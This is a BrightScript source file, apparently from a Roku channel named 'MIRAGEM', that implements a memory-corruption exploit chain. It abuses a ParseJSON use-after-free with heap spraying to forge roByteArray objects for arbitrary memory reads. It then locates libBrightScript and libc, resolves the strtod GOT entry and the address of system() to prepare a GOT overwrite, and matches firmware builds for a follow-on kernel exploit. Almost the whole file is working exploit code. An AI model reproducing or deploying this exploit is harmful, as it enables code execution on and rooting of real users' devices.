    if Left(t, 2) = "0x" then t = Mid(t, 3)
    n = 0
    for i = 1 to Len(t)
        c = Mid(t, i, 1)
        d = -1
        if c >= "0" and c <= "9" then
            d = Asc(c) - 48
        else if c >= "a" and c <= "f" then
            d = Asc(c) - 87
        end if
        if d < 0 then return n
        n = n * 16 + d
    end for
    return n
end function

sub queueRootCheck()
    if m.rootCheckPending then return
    if m.reqPending then return
    m.rootCheckPending = true
    queueReq("http://127.0.0.1:8090/api/status", "GET", "", "rootcheck", invalid)
end sub

function fieldStr(o as Object, k as String) as String
    if o = invalid or type(o) <> "roAssociativeArray" then return ""
    if not o.DoesExist(k) then return ""
    v = o[k]
    if v = invalid then return ""
    if type(v) = "String" then return v
    if type(v) = "Integer" then return Str(v).Trim()
    if type(v) = "LongInteger" then return Str(v).Trim()
    return ""
end function

function fieldStrCi(o as Object, k as String) as String
    if o = invalid or type(o) <> "roAssociativeArray" then return ""
    if o.DoesExist(k) then return fieldStr(o, k)
    lk = LCase(k)
    for each kk in o
        if LCase(kk) = lk then return fieldStr(o, kk)
    end for
    return ""
end function

function getDeviceInfo() as Object
    res = { model: "?", modelName: "", modelNumber: "", os: "?", build: "?", buildNumber: "", raw: "", ecp: false }
    di = CreateObject("roDeviceInfo")
    if di <> invalid then
        mstr = di.GetModel()
        if type(mstr) = "String" then res.model = mstr
        osv = di.GetOSVersion()
        if type(osv) = "roAssociativeArray" then
            if osv.DoesExist("major") and osv.DoesExist("minor") and osv.DoesExist("revision") then
                maj = "" + osv["major"]
                mnr = "" + osv["minor"]
                rev = "" + osv["revision"]
                bld = ""
                if osv.DoesExist("build") then bld = "" + osv["build"]
                res.os = maj + "." + mnr + "." + rev
                res.build = bld
            end if
        else if type(osv) = "String" then
            res.os = osv
        end if
        if res.os = "?" or res.os = "0.0.0" or res.os = ".." then
            ver = di.GetVersion()
            if type(ver) = "String" then res.raw = "GetVersion=" + ver
        end if
    end if
    e = m.installer.ecpInfo
    if e <> invalid then
        res.ecp = true
        sv = getStr(e, "software-version")
        sb = getStr(e, "software-build")
        bn = getStr(e, "build-number")
        mn = getStr(e, "model-number")
        mname = getStr(e, "model-name")
        if sv <> "" then res.os = sv
        if sb <> "" then res.build = sb
        if bn <> "" then res.buildNumber = bn
        if mn <> "" then res.modelNumber = mn
        if mname <> "" then res.modelName = mname
        if res.raw <> "" then res.raw = res.raw + " "
        res.raw = res.raw + "ECP=" + sv + "/" + sb + "/" + bn
    end if
    print "MIRAGEM: devinfo raw model="; res.model; " modelNumber="; res.modelNumber; " modelName="; res.modelName; " os="; res.os; " build="; res.build; " buildNumber="; res.buildNumber; " ecp="; res.ecp; " "; res.raw
    return res
end function

function hexDigitValue(c as String) as Integer
    if c >= "0" and c <= "9" then return Asc(c) - 48
    if c >= "a" and c <= "f" then return Asc(c) - 87
    if c >= "A" and c <= "F" then return Asc(c) - 55
    return 0
end function

function hexByteAt(txt as String, idx as Integer) as Integer
    c1 = Mid(txt, idx, 1)
    c2 = Mid(txt, idx + 1, 1)
    d1 = 0
    if c1 >= "0" and c1 <= "9" then
        d1 = Asc(c1) - 48
    else if c1 >= "a" and c1 <= "f" then
        d1 = Asc(c1) - 87
    else if c1 >= "A" and c1 <= "F" then
        d1 = Asc(c1) - 55
    end if
    d2 = 0
    if c2 >= "0" and c2 <= "9" then
        d2 = Asc(c2) - 48
    else if c2 >= "a" and c2 <= "f" then
        d2 = Asc(c2) - 87
    else if c2 >= "A" and c2 <= "F" then
        d2 = Asc(c2) - 55
    end if
    return d1 * 16 + d2
end function

function addrBytes(s as String) as Object
    t = TrimStr("" + s)
    if Left(t, 2) = "0x" or Left(t, 2) = "0X" then t = Mid(t, 3)
    while Len(t) < 8
        t = "0" + t
    end while
    if Len(t) > 8 then t = Right(t, 8)
    b = []
    b.Push(hexByteAt(t, 7))
    b.Push(hexByteAt(t, 5))
    b.Push(hexByteAt(t, 3))
    b.Push(hexByteAt(t, 1))
    return b
end function

function hexHigh3(s as String) as LongInteger
    b = addrBytes(s)
    return b[1] + b[2] * 256 + b[3] * 65536
end function

function high3ToHex(h as LongInteger) as String
    x = h
    if x < 0 then x = x + 16777216.0
    s = ""
    digits = "0123456789abcdef"
    for i = 0 to 5
        d = x - Int(x / 16.0) * 16.0
        s = Mid(digits, Int(d) + 1, 1) + s
        x = Int(x / 16.0)
    end for
    return s
end function

function targetClassHigh3(t as Object) as LongInteger
    if t = invalid or type(t) <> "roAssociativeArray" then return -1
    if not t.DoesExist("libbrightscript") then return -1
    lb = t["libbrightscript"]
    if lb = invalid or type(lb) <> "roAssociativeArray" then return -1
    cls = getStr(lb, "ro_string_class")
    if cls = "" then return -1
    return hexHigh3(cls)
end function

function candidatesText(a as Object) as String
    if a = invalid or a.Count() = 0 then return "(nenhum)"
    s = ""
    for each h in a
        if s <> "" then s = s + ","
        s = s + "0x" + high3ToHex(h)
    end for
    return s
end function

function addCandidate(arr as Object, h as LongInteger) as Integer
    if h <= 0 or h > &hffffff then return 0
    b1 = h and 255
    b2 = (h >> 8) and 255
    b3 = (h >> 16) and 255
    if b1 = 0 or b2 = 0 or b3 = 0 then return 0
    for each x in arr
        if x = h then return 0
    end for
    if arr.Count() < 24 then arr.Push(h)
    return 1
end function


' ---------------------------------------------------------------- descoberta dinamica ParseJSON UAF (sem tabela)
function dynHexNib(n as Integer) as String
    digits = "0123456789abcdef"
    return Mid(digits, n + 1, 1)
end function
function dynHex2(b as Integer) as String
    if b < 0 then b = b + 256
    return dynHexNib(Int(b / 16)) + dynHexNib(b and 15)
end function
function dynHexByteAsciiHex(b as Integer) as String
    digits = "0123456789abcdef"
    c = Mid(digits, Int(b / 16) + 1, 1)
    d = Mid(digits, (b and 15) + 1, 1)
    return dynHex2(Asc(c)) + dynHex2(Asc(d))
end function
function dynHex32Raw(x as LongInteger) as String
    v = x
    s = ""
    for i = 0 to 3
        s = s + dynHex2(v and 255)
        v = v >> 8
    end for
    return s
end function
function dynJsonEscHexByte(b as Integer) as String
    if b = 0 then return ""
    if b = 34 or b = 92 then return "5c" + dynHex2(b)
    if b < 32 or b = 127 then return "5c753030" + dynHexByteAsciiHex(b)
    return dynHex2(b)
end function
function dynJsonEscHex32(x as LongInteger) as String
    v = x
    s = ""
    for i = 0 to 3
        b = v and 255
        s = s + dynJsonEscHexByte(b)
        v = v >> 8
    end for
    return s
end function
function dynUniq8(k as Integer) as String
    return "u" + Right("0000000" + Str(k).Trim(), 7)
end function
function dynPtrHex(p as LongInteger) as String
    v = p
    b0 = v and 255
    v = v >> 8
    b1 = v and 255
    v = v >> 8
    b2 = v and 255
    v = v >> 8
    b3 = v and 255
    return dynHex2(b3) + dynHex2(b2) + dynHex2(b1) + dynHex2(b0)
end function
function dynU32(x as LongInteger) as LongInteger
    if x < 0 then return x + 4294967296.0
    return x
end function
function dynPtrHasZero(p as LongInteger) as Boolean
    v = p
    for i = 0 to 3
        if (v and 255) = 0 then return true
        v = v >> 8
    end for
    return false
end function
function dynChooseBufBase(addr as LongInteger, marginStart as LongInteger) as LongInteger
    mrg = marginStart
    w = addr - mrg
    mrg = mrg + (w and 3)
    for t = 0 to 4096
        w = addr - mrg
        if w > 65536 and not dynPtrHasZero(w) then return w
        mrg = mrg + 16
    end for
    return 0
end function
function dynLeak(st as Object) as LongInteger
    raw = ReadAsciiFile("pkg:/discovery_class.json")
    if raw = invalid or raw = "" then return 0
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    drain = []
    for i = 1 to 512
        da = CreateObject("roByteArray")
        da.FromAsciiString("12345678"): drain.Push(da)
        db = CreateObject("roByteArray")
        db.FromAsciiString("1234567890123"): drain.Push(db)
        dc = CreateObject("roByteArray")
        dc.FromAsciiString("123456789012345678901234567890"): drain.Push(dc)
    end for
    j = ParseJSON(raw)
    if j = invalid then return 0
    xs = []
    for i = 1 to 64
        xs.Push(CreateObject("roByteArray"))
    end for
    j["d0"] = 1
    best = 0
    for i = 0 to xs.Count() - 1
        xs[i].FromHexString("31323334353637385a")
        v = xs[i].GetSignedLong(2)
        if v < 0 then v = v + 4294967296.0
        if (v and 255) = 90 then
            h = v >> 8
            if h >= &h10000 and h <= &hffffff then
                b1 = h and 255
                b2 = (h >> 8) and 255
                b3 = (h >> 16) and 255
                if b1 <> 0 and b2 <> 0 and b3 <> 0 then
                    best = v
                    exit for
                end if
            end if
        end if
    end for
    st["leakHold"] = hold
    st["leakDrain"] = drain
    st["leakJ"] = j
    st["leakX"] = xs
    if st["leakRefs"] = invalid then st["leakRefs"] = []
    st["leakRefs"].Push({ hold: hold, drain: drain, j: j, xs: xs })
    return best
end function
sub dynPrepTemplate(st as Object)
    if st["pre"] <> invalid then return
    tpl = ReadAsciiFile("pkg:/discovery_split.json").Trim()
    km = "########"
    kp = Instr(1, tpl, km)
    st["pre"] = Left(tpl, kp - 1)
    st["suf"] = Mid(tpl, kp + 8)
    st["seq"] = 0
    st["keep"] = []
    st["spray"] = []
end sub
sub dynSetupReader(st as Object, domain as LongInteger, addr as LongInteger)
    dynPrepTemplate(st)
    st["seq"] = st["seq"] + 1
    src = st["pre"] + dynUniq8(st["seq"]) + st["suf"]
    rdataHex = "41414141" + dynHex32Raw(domain) + dynHex32Raw(addr) + "41414141"
    ys = []
    for i = 1 to 64
        ys.Push(CreateObject("roByteArray"))
    end for
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    drain = []
    for i = 1 to 512
        da = CreateObject("roByteArray")
        da.FromAsciiString("12345678"): drain.Push(da)
        db = CreateObject("roByteArray")
        db.FromAsciiString("1234567890123"): drain.Push(db)
        dc = CreateObject("roByteArray")
        dc.FromAsciiString("123456789012345678901234567890"): drain.Push(dc)
    end for
    if st["setupRefs"] = invalid then st["setupRefs"] = []
    st["setupRefs"].Push({ hold: hold, drain: drain })
    j = ParseJSON(src)
    for i = 0 to ys.Count() - 1
        ys[i].FromHexString(rdataHex)
    end for
    st["keep"].Push(j)
    st["spray"].Push(ys)
    st["rJ"] = j
    st["rYs"] = ys
    out = CreateObject("roByteArray")
    out.FromAsciiString("PPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPP")
    st["out"] = out
end sub
function dynFakeRead(st as Object, domain as LongInteger, addr as LongInteger) as Object
    rdataHex = "41414141" + dynHex32Raw(domain) + dynHex32Raw(addr) + "41414141"
    ys = st["rYs"]
    for i = 0 to ys.Count() - 1
        ys[i].FromHexString(rdataHex)
    end for
    v = st["rJ"]["a"]
    out = st["out"]
    r = out.FromAsciiString(v)
    return out
end function
sub dynCleanupReader(st as Object)
    j = st["rJ"]
    if j <> invalid then j["d0"] = 1
    st["spray"] = invalid
    st["keep"] = invalid
    st["rJ"] = invalid
    st["rYs"] = invalid
    st["out"] = invalid
end sub
function dynFindClassByName(st as Object, domain as LongInteger, page as LongInteger, wantHex as String, startCls as LongInteger) as LongInteger
    cls = startCls
    seen = 0
    while cls > 4096 and seen < 64
        seen = seen + 1
        b = dynFakeRead(st, domain, cls)
        if b.Count() < 12 then return 0
        nxt = dynU32(b.GetSignedLong(1))
        namep = dynU32(b.GetSignedLong(2))
        if namep <= 4096 then return 0
        nb = dynFakeRead(st, domain, namep)
        if nb.Count() > 0 and nb.ToHexString() = wantHex then return cls
        if nxt = cls or nxt <= 4096 then return 0
        if (nxt and &hfff00000) <> (page and &hfff00000) then return 0
        cls = nxt
    end while
    return 0
end function
function dynFindLibBaseByReader(st as Object, domain as LongInteger, ptr as LongInteger) as LongInteger
    page = Int(ptr / 4096) * 4096
    for i = 0 to 1024
        b = dynFakeRead(st, domain, page)
        if b.Count() >= 4 then
            hx = b.ToHexString()
            if Left(hx, 8) = "7F454C46" then return page
        end if
        if page < 4096 then exit for
        page = page - 4096
    end for
    return 0
end function
function dynFullFakeGroom(st as Object, tplFile as String, keyLetter as String, robaClass as LongInteger, page as LongInteger, bufBase as LongInteger) as Object
    domain = page + 1
    listNext = page + &h30
    listPrev = page + &h34
    if dynPtrHasZero(robaClass) or dynPtrHasZero(domain) or dynPtrHasZero(listNext) or dynPtrHasZero(listPrev) or dynPtrHasZero(bufBase) then
        print "MIRAGEM: dyn fake ptr contem byte zero; abortando"
        return invalid
    end if
    fakeHex = dynJsonEscHex32(listNext) + dynJsonEscHex32(listPrev) + dynJsonEscHex32(robaClass) + dynJsonEscHex32(&h41414141) + dynJsonEscHex32(&h42424242) + dynJsonEscHex32(domain) + dynJsonEscHex32(bufBase) + dynJsonEscHex32(&h20202020) + "ffffff"
    rba = CreateObject("roByteArray")
    rba.FromHexString(fakeHex)
    fakeEsc = rba.ToAsciiString()
    raw = ReadAsciiFile(tplFile)
    if raw = invalid or raw = "" then return invalid
    marker = "FAKEPLACEHOLDER00"
    mp = Instr(1, raw, marker)
    if mp = 0 then return invalid
    pre = Left(raw, mp - 1)
    suf = Mid(raw, mp + Len(marker))
    src = pre + fakeEsc + suf
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    if st["fakeHolds"] = invalid then st["fakeHolds"] = []
    st["fakeHolds"].Push(hold)
    j = ParseJSON(src)
    if j = invalid then return invalid
    if st["fakeJs"] = invalid then st["fakeJs"] = []
    st["fakeJs"].Push(j)
    return j[keyLetter]
end function
function dynFaByte(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    idx = addr - W
    if idx < 0 or idx > &hffffff then return -1
    b = v.GetSignedByte(Int(idx))
    if b < 0 then b = b + 256
    return b
end function
function dynFaU32(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    diff = addr - W
    if diff < 0 or diff > &hfffffc then return -1
    if (diff and 3) <> 0 then return -2
    idx = Int(diff / 4)
    x = v.GetSignedLong(idx)
    if x < 0 then x = x + 4294967296.0
    return x
end function
function dynFaU16(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    lo = dynFaByte(v, W, addr)
    hi = dynFaByte(v, W, addr + 1)
    if lo < 0 or hi < 0 then return -1
    return lo + hi * 256
end function
function dynFaCStr(v as Object, W as LongInteger, addr as LongInteger, maxLen as Integer) as String
    s2 = ""
    for i = 0 to maxLen - 1
        b = dynFaByte(v, W, addr + i)
        if b <= 0 then exit for
        s2 = s2 + Chr(b)
    end for
    return s2
end function
function dynElfDynPtr(val as LongInteger, loadBias as LongInteger, elfAddr as LongInteger) as LongInteger
    if loadBias = 0 then return val
    if val >= elfAddr and val < (elfAddr + 16777216) then return val
    return loadBias + val
end function
function dynElfInfo(v as Object, W as LongInteger, elfAddr as LongInteger) as Object
    if dynFaU32(v, W, elfAddr) <> &h464c457f then return invalid
    phoff = dynFaU32(v, W, elfAddr + &h1c)
    phentsize = dynFaU16(v, W, elfAddr + &h2a)
    phnum = dynFaU16(v, W, elfAddr + &h2c)
    if phoff < 0 or phentsize < 32 or phnum <= 0 or phnum > 32 then return invalid
    loadVaddr = -1
    dynVaddr = 0
    for i = 0 to phnum - 1
        ph = elfAddr + phoff + i * phentsize
        typ = dynFaU32(v, W, ph)
        if typ = 1 and loadVaddr < 0 then loadVaddr = dynFaU32(v, W, ph + 8)
        if typ = 2 then dynVaddr = dynFaU32(v, W, ph + 8)
    end for
    if loadVaddr < 0 or dynVaddr = 0 then return invalid
    loadBias = elfAddr - loadVaddr
    return { loadBias: loadBias, dynAddr: loadBias + dynVaddr, elfAddr: elfAddr }
end function
function dynReadDynamic(v as Object, W as LongInteger, info as Object) as Object
    d = { symtab: 0, strtab: 0, strsz: 0, syment: 0, jmprel: 0, pltrelsz: 0, pltrel: 0, rel: 0, relsz: 0, gnuhash: 0, hash: 0 }
    addr = info.dynAddr
    for i = 0 to 63
        tag = dynFaU32(v, W, addr + i * 8)
        if tag = 0 then exit for
        val = dynFaU32(v, W, addr + i * 8 + 4)
        if tag = 6 then d.symtab = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 5 then d.strtab = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 10 then d.strsz = val
        if tag = 11 then d.syment = val
        if tag = 23 then d.jmprel = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 2 then d.pltrelsz = val
        if tag = 20 then d.pltrel = val
        if tag = 17 then d.rel = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 18 then d.relsz = val
        if tag = &h6ffffef5 then d.gnuhash = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 4 then d.hash = dynElfDynPtr(val, info.loadBias, info.elfAddr)
    end for
    return d
end function
function dynSymNameMatches(v as Object, W as LongInteger, symtab as LongInteger, syment as LongInteger, strtab as LongInteger, symIdx as Integer, target as String) as Boolean
    if symIdx <= 0 then return false
    symAddr = symtab + symIdx * syment
    stName = dynFaU32(v, W, symAddr)
    if stName <= 0 then return false
    return dynFaCStr(v, W, strtab + stName, 64) = target
end function
function dynScanRelTable(v as Object, W as LongInteger, info as Object, d as Object, relAddr as LongInteger, relSize as LongInteger, target as String) as LongInteger
    if relAddr <= 0 or relSize <= 0 then return 0
    count = Int(relSize / 8)
    for i = 0 to count - 1
        ra = relAddr + i * 8
        off = dynFaU32(v, W, ra)
        ri = dynFaU32(v, W, ra + 4)
        if off >= 0 and ri > 0 then
            symIdx = Int(ri / 256)
            rtype = ri - symIdx * 256
            if rtype = 22 or rtype = 21 then
                if dynSymNameMatches(v, W, d.symtab, d.syment, d.strtab, symIdx, target) then
                    return info.loadBias + off
                end if
            end if
        end if
    end for
    return 0
end function
function dynFindGotForSymbol(v as Object, W as LongInteger, info as Object, d as Object, target as String) as LongInteger
    got = dynScanRelTable(v, W, info, d, d.jmprel, d.pltrelsz, target)
    if got = 0 then got = dynScanRelTable(v, W, info, d, d.rel, d.relsz, target)
    return got
end function
function dynGnuHashOf(name as String) as Double
    h = 5381.0
    for i = 1 to Len(name)
        c = Asc(Mid(name, i, 1))
        h = h * 33.0 + c
        h = h - Int(h / 4294967296.0) * 4294967296.0
    end for
    return h
end function
function dynLookupGnuSymbol(v as Object, W as LongInteger, info as Object, d as Object, target as String) as LongInteger
    gh = d.gnuhash
    if gh <= 0 then return 0
    nbuckets = dynFaU32(v, W, gh)
    symoffset = dynFaU32(v, W, gh + 4)
    bloomSize = dynFaU32(v, W, gh + 8)
    if nbuckets <= 0 or bloomSize <= 0 then return 0
    buckets = gh + 16 + bloomSize * 4
    chains = buckets + nbuckets * 4
    h = dynGnuHashOf(target)
    bidx = h mod nbuckets
    idx = dynFaU32(v, W, buckets + Int(bidx) * 4)
    if idx < symoffset then return 0
    h2 = h mod 2
    for stp = 0 to 100000
        cv = dynFaU32(v, W, chains + Int(idx - symoffset) * 4)
        if cv < 0 then return 0
        cv2 = cv mod 2
        if cv2 = h2 then
            symAddr = d.symtab + idx * d.syment
            stName = dynFaU32(v, W, symAddr)
            if stName > 0 then
                if dynFaCStr(v, W, d.strtab + stName, 64) = target then
                    stVal = dynFaU32(v, W, symAddr + 4)
                    if stVal >= 0 then return info.loadBias + stVal
                    return 0
                end if
            end if
        end if
        if cv2 <> 0 then exit for
        idx = idx + 1
    end for
    return 0
end function
function dynFindLibBaseByFake(v as Object, W as LongInteger, startAddr as LongInteger) as LongInteger
    page = Int(startAddr / 4096) * 4096
    for i = 0 to 4096
        if page < W then exit for
        val = dynFaU32(v, W, page)
        if val = &h464c457f then return page
        page = page - 4096
    end for
    return 0
end function
function dynPrepareParseJson() as Boolean
    st = { summary: "" }
    m.installer.disc = st
    m.installer.discOk = false
    print "MIRAGEM: dyn start (runtime discovery sem tabela)"
    leak = 0
    high3 = 0
    for attempt = 1 to 4
        leak = dynLeak(st)
        high3 = leak >> 8
        print "MIRAGEM: dyn leak try="; attempt; " leak="; leak
        if leak > 0 and (leak and 255) = 90 and high3 >= &h10000 and high3 <= &hffffff then
            b1 = high3 and 255
            b2 = (high3 >> 8) and 255
            b3 = (high3 >> 16) and 255
            if b1 <> 0 and b2 <> 0 and b3 <> 0 then exit for
        end if
        leak = 0
    end for
    if leak <= 0 then
        st["summary"] = "Discovery dinamica: p11b/split nao retornou classHigh3 valido apos tentativas"
        m.installer.discSummary = st["summary"]
        return false
    end if
    page = (leak >> 8) * 256
    domain = page + 1
    print "MIRAGEM: dyn classHigh3=0x"; dynPtrHex(leak >> 8); " page=0x"; dynPtrHex(page)
    dynSetupReader(st, domain, page + 4)
    found = 0
    libNamePtr = 0
    for low = 0 to 252 step 4
        b = dynFakeRead(st, domain, page + low)
        if b.Count() = 12 then
            np = dynU32(b.GetSignedLong(2))
            if np > 4096 and np < 4294967296.0 then
                nb = dynFakeRead(st, domain, np)
                if nb.Count() > 0 and nb.ToHexString() = "726F537472696E67" then
                    found = page + low
                    libNamePtr = np
                    exit for
                end if
            end if
        end if
    end for
    if found = 0 then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: classe roString nao encontrada em page=0x" + dynPtrHex(page)
        m.installer.discSummary = st["summary"]
        return false
    end if
    roba = dynFindClassByName(st, domain, page, "726F427974654172726179", found)
    if roba = 0 then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: classe roByteArray nao encontrada a partir de 0x" + dynPtrHex(found)
        m.installer.discSummary = st["summary"]
        return false
    end if
    libBase = dynFindLibBaseByReader(st, domain, libNamePtr)
    if libBase = 0 then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: base ELF libBrightScript nao encontrada a partir de 0x" + dynPtrHex(libNamePtr)
        m.installer.discSummary = st["summary"]
        return false
    end if
    print "MIRAGEM: dyn roString=0x"; dynPtrHex(found); " roByteArray=0x"; dynPtrHex(roba); " libBrightScript=0x"; dynPtrHex(libBase)
    buf1 = dynChooseBufBase(libBase, &h111104)
    if buf1 = 0 then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: nao foi possivel escolher janela de leitura para libBrightScript"
        m.installer.discSummary = st["summary"]
        return false
    end if
    v1 = dynFullFakeGroom(st, "pkg:/discovery_fake_lib.json", "b", roba, page, buf1)
    if v1 = invalid then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: falha ao criar fake roByteArray (libBrightScript)"
        m.installer.discSummary = st["summary"]
        return false
    end if
    verify = dynFaU32(v1, buf1, libBase)
    if verify <> &h464c457f then
        dynCleanupReader(st)
        st["summary"] = "Discovery dinamica: fake roByteArray nao leu ELF libBrightScript (verify=" + Str(verify).Trim() + ")"
        m.installer.discSummary = st["summary"]
        return false
    end if
    dynCleanupReader(st)
    print "MIRAGEM: dyn fake lib ok buf=0x"; dynPtrHex(buf1); " ELF ok; reader limpo"
    x = Val("1")
    info1 = dynElfInfo(v1, buf1, libBase)
    if info1 = invalid then
        st["summary"] = "Discovery dinamica: ELF libBrightScript invalido"
        m.installer.discSummary = st["summary"]
        return false
    end if
    dyn1 = dynReadDynamic(v1, buf1, info1)
    gotStrtod = dynFindGotForSymbol(v1, buf1, info1, dyn1, "strtod")
    if gotStrtod <= 0 then
        st["summary"] = "Discovery dinamica: GOT strtod nao encontrado via ELF/dynamic/rel.plt"
        m.installer.discSummary = st["summary"]
        return false
    end if
    strtod = dynFaU32(v1, buf1, gotStrtod)
    if strtod <= 0 then
        st["summary"] = "Discovery dinamica: GOT strtod invalida"
        m.installer.discSummary = st["summary"]
        return false
    end if
    print "MIRAGEM: dyn GOT strtod=0x"; dynPtrHex(gotStrtod); " strtod=0x"; dynPtrHex(strtod)
    buf2 = dynChooseBufBase(strtod, &h400104)
    if buf2 = 0 then
        st["summary"] = "Discovery dinamica: nao foi possivel escolher janela de leitura para libc"
        m.installer.discSummary = st["summary"]
        return false
    end if
    v2 = dynFullFakeGroom(st, "pkg:/discovery_fake_libc.json", "p", roba, page, buf2)
    if v2 = invalid then
        st["summary"] = "Discovery dinamica: falha ao criar fake roByteArray (libc)"
        m.installer.discSummary = st["summary"]
        return false
    end if
    libcBase = dynFindLibBaseByFake(v2, buf2, strtod)
    if libcBase = 0 then
        st["summary"] = "Discovery dinamica: base ELF libc nao encontrada a partir de strtod=0x" + dynPtrHex(strtod)
        m.installer.discSummary = st["summary"]
        return false
    end if
    info2 = dynElfInfo(v2, buf2, libcBase)
    if info2 = invalid then
        st["summary"] = "Discovery dinamica: ELF libc invalido"
        m.installer.discSummary = st["summary"]
        return false
    end if
    dyn2 = dynReadDynamic(v2, buf2, info2)
    sysAddr = dynLookupGnuSymbol(v2, buf2, info2, dyn2, "system")
    if sysAddr <= 0 then
        st["summary"] = "Discovery dinamica: symbol system nao encontrado em libc (GNU_HASH)"
        m.installer.discSummary = st["summary"]
        return false
    end if
    idxG = gotStrtod - buf1
    if idxG < 0 or idxG > &hfffffc then
        st["summary"] = "Discovery dinamica: offset da GOT fora da janela"
        m.installer.discSummary = st["summary"]
        return false
    end if
    st["discPage"] = page
    st["discRoString"] = found
    st["discRoByteArray"] = roba
    st["discLibBase"] = libBase
    st["discLibcBase"] = libcBase
    st["discGotStrtod"] = gotStrtod
    st["discStrtod"] = strtod
    st["discSysAddr"] = sysAddr
    st["discIdxByte"] = Int(idxG)
    st["discBuf1"] = buf1
    st["discBuf2"] = buf2
    st["discV1"] = v1
    st["discV2"] = v2
    summary = "libBrightScript=0x" + dynPtrHex(libBase) + " roString=0x" + dynPtrHex(found) + " roByteArray=0x" + dynPtrHex(roba) + " GOT strtod=0x" + dynPtrHex(gotStrtod) + " strtod=0x" + dynPtrHex(strtod) + " libc=0x" + dynPtrHex(libcBase) + " system=0x" + dynPtrHex(sysAddr)
    st["summary"] = summary
    m.installer.discSummary = summary
    m.installer.fakeV = v1
    if st["fakeJs"] <> invalid and st["fakeJs"].Count() > 0 then m.installer.fakeJ = st["fakeJs"][0]
    m.installer.origStrtod = strtod
    m.installer.sysAddr = sysAddr
    m.installer.idxByte = Int(idxG)
    m.installer.gotOverwritten = false
    m.installer.discOk = true
    print "MIRAGEM: dyn ok "; summary
    return true
end function

function findParseJsonTarget(info as Object) as Object
    if m.bsTargets = invalid then return invalid
    print "MIRAGEM: findParseJsonTarget raw os='"; info.os; "' build='"; info.build; "' buildNumber='"; info.buildNumber; "' model='"; info.model; "' ecp="; info.ecp
    for each t in m.bsTargets
        tos = getStr(t, "os")
        sb = getStr(t, "software_build")
        tbuild = getStr(t, "build")
        suffix = tbuild
        p = Instr(1, tbuild, ".")
        if p > 0 then suffix = Mid(tbuild, p + 1)
        osOk = osCompatible(tos, info)
        buildOk = false
        if sb <> "" and (TrimStr(info.build) = sb or TrimStr(info.build) = tos + "." + sb) then buildOk = true
        if suffix <> "" and Instr(1, info.buildNumber, suffix) > 0 then buildOk = true
        if tbuild <> "" and Instr(1, info.raw, tbuild) > 0 then buildOk = true
        print "MIRAGEM: target "; getStr(t, "id"); " osOk="; osOk; " buildOk="; buildOk
        print "MIRAGEM: target need os='"; tos; "' sb='"; sb; "' suffix='"; suffix; "' dev os='"; info.os; "' build='"; info.build; "' buildNumber='"; info.buildNumber; "'"
        if osOk and buildOk then
            print "MIRAGEM: ParseJSON target MATCH "; getStr(t, "id")
            return t
        end if
    end for
    print "MIRAGEM: ParseJSON target MISMATCH (OS/build fora de targets.json)"
    return invalid
end function

function findKernelTarget(kernelText as String, info as Object) as Object
    if m.kernelTargets = invalid then return invalid
    ver = kvLine(kernelText, "VERSION")
    uname = kvLine(kernelText, "UNAME")
    buildline = kvLine(kernelText, "BUILD")
    plid = kvLine(kernelText, "PLID")
    print "MIRAGEM: kernel raw VERSION='"; ver; "' UNAME='"; uname; "' BUILD='"; buildline; "' PLID='"; plid; "'"
    for each kt in m.kernelTargets
        kver = getStr(kt, "kernel")
        kbuild = getStr(kt, "build")
        karch = getStr(kt, "arch")
        kos = getStr(kt, "os")
        suffix = kbuild
        p = Instr(1, kbuild, ".")
        if p > 0 then suffix = Mid(kbuild, p + 1)
        kernelOk = kver <> "" and (Instr(1, ver, kver) > 0 or Instr(1, uname, kver) > 0)
        archOk = karch = "" or Instr(1, LCase(uname), LCase(karch)) > 0
        buildOk = false
        if suffix <> "" then
            if Instr(1, buildline, suffix) > 0 or Instr(1, plid, suffix) > 0 then buildOk = true
            if Instr(1, "" + info.buildNumber, suffix) > 0 then buildOk = true
        end if
        osOk = osCompatible(kos, info)
        print "MIRAGEM: kernel target "; getStr(kt, "id"); " kernelOk="; kernelOk; " archOk="; archOk; " buildOk="; buildOk; " osOk="; osOk
        print "MIRAGEM: kernel need ver='"; kver; "' arch='"; karch; "' suffix='"; suffix; "' os='"; kos
        print "MIRAGEM: kernel dev VERSION='"; ver; "' UNAME='"; uname; "' BUILD='"; buildline; "' PLID='"; plid; "' ECPbn='"; info.buildNumber; "'"
        if kernelOk and archOk and buildOk and osOk then
            print "MIRAGEM: kernel target MATCH "; getStr(kt, "id")
            return kt
        end if
    end for
    print "MIRAGEM: kernel target MISMATCH -> GhostLock bloqueado (fallback seguro)"
    return invalid
end function

sub resetInstallerLog()
    m.installer.logText = ""
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = ""
end sub

sub instLogLine(s as String)
    if s = invalid then s = ""
    t = m.installer.logText
    if Len(t) > 0 then t = t + Chr(10)
    t = t + s
    if Len(t) > 2600 then t = Right(t, 2600)
    m.installer.logText = t
